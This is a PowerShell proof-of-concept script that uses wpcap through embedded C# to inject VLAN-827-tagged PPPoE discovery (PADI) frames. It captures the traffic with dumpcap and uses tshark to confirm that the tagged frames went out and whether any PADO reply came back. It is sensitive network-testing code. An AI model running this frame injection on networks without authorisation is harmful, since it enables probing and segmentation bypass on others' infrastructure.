$ErrorActionPreference='Stop'
$src = @'
using System;
using System.Runtime.InteropServices;
public static class Pcap {
    [DllImport("wpcap.dll", CallingConvention=CallingConvention.Cdecl)]
    public static extern IntPtr pcap_open_live(string dev, int snaplen, int promisc, int to_ms, byte[] errbuf);
    [DllImport("wpcap.dll", CallingConvention=CallingConvention.Cdecl)]
    public static extern int pcap_sendpacket(IntPtr p, byte[] buf, int size);
    [DllImport("wpcap.dll", CallingConvention=CallingConvention.Cdecl)]
    public static extern void pcap_close(IntPtr p);
    public static string Send(string dev, byte[] frame) {
        byte[] err = new byte[256];
        IntPtr h = pcap_open_live(dev, 65536, 1, 100, err);
        if (h == IntPtr.Zero) return "OPEN_FAIL";
        int r = pcap_sendpacket(h, frame, frame.Length);
        pcap_close(h);
        return r==0 ? "SENT_OK" : "SEND_FAIL";
    }
}
'@
Add-Type -TypeDefinition $src -Language CSharp
function New-PADI([int]$vlan,[byte[]]$srcmac){
    $ms=New-Object System.IO.MemoryStream;$bw=New-Object System.IO.BinaryWriter($ms)
    $bw.Write([byte[]]@(0xff,0xff,0xff,0xff,0xff,0xff));$bw.Write($srcmac)
    $bw.Write([byte[]]@(0x81,0x00));$tci=($vlan -band 0x0FFF)
    $bw.Write([byte]([Math]::Floor($tci/256)));$bw.Write([byte]($tci -band 0xFF))
    $bw.Write([byte[]]@(0x88,0x63));$bw.Write([byte]0x11);$bw.Write([byte]0x09);$bw.Write([byte[]]@(0x00,0x00))
    $tb=[byte[]]@(0x01,0x01,0x00,0x00,0x01,0x03,0x00,0x04,0xde,0xad,0xbe,0xef)
    $bw.Write([byte]([Math]::Floor($tb.Length/256)));$bw.Write([byte]($tb.Length -band 0xFF));$bw.Write($tb)
    $f=$ms.ToArray();if($f.Length -lt 60){$f+=New-Object byte[] (60-$f.Length)};return ,$f
}
$dc="C:\Program Files\Wireshark\dumpcap.exe"
$ts="C:\Program Files\Wireshark\tshark.exe"
$dev="\Device\NPF_{E48B3EFA-6CE6-49C6-84F0-69470E684ADD}"
$srcmac=[byte[]]@(0xc8,0x5b,0x76,0x27,0x07,0x9f)
$pm="C:\Windows\Temp\poc_cap.pcapng"
Remove-Item $pm -ErrorAction SilentlyContinue
$cm=Start-Process -FilePath $dc -ArgumentList @('-i',$dev,'-w',$pm,'-a','duration:8') -PassThru -WindowStyle Hidden
Start-Sleep 3
# send 3 PADIs on VLAN 827
$frame=New-PADI -vlan 827 -srcmac $srcmac
1..3 | ForEach-Object { [Pcap]::Send($dev,$frame) | Out-Null; Start-Sleep -Milliseconds 300 }
Write-Output "sent 3 PADI on vlan 827"
Wait-Process -Id $cm.Id -Timeout 10 -ErrorAction SilentlyContinue
Start-Sleep 1
Write-Output "--- our injected PADI seen egressing with tag? ---"
& $ts -r $pm -Y "eth.src==<REDACTED_MAC> && pppoed.code==0x09" -T fields -e frame.number -e vlan.id -e eth.type -e pppoed.code 2>$null
Write-Output "--- any PADO(0x07) returned? ---"
& $ts -r $pm -Y "pppoed.code==0x07" -T fields -e frame.number -e vlan.id -e eth.src 2>$null
$c=(& $ts -r $pm -Y "eth.src==<REDACTED_MAC> && pppoed.code==0x09 && vlan.id==827" 2>$null | Measure-Object).Count
Write-Output ("VERIFY injected tagged-827 PADI count on wire = " + $c)
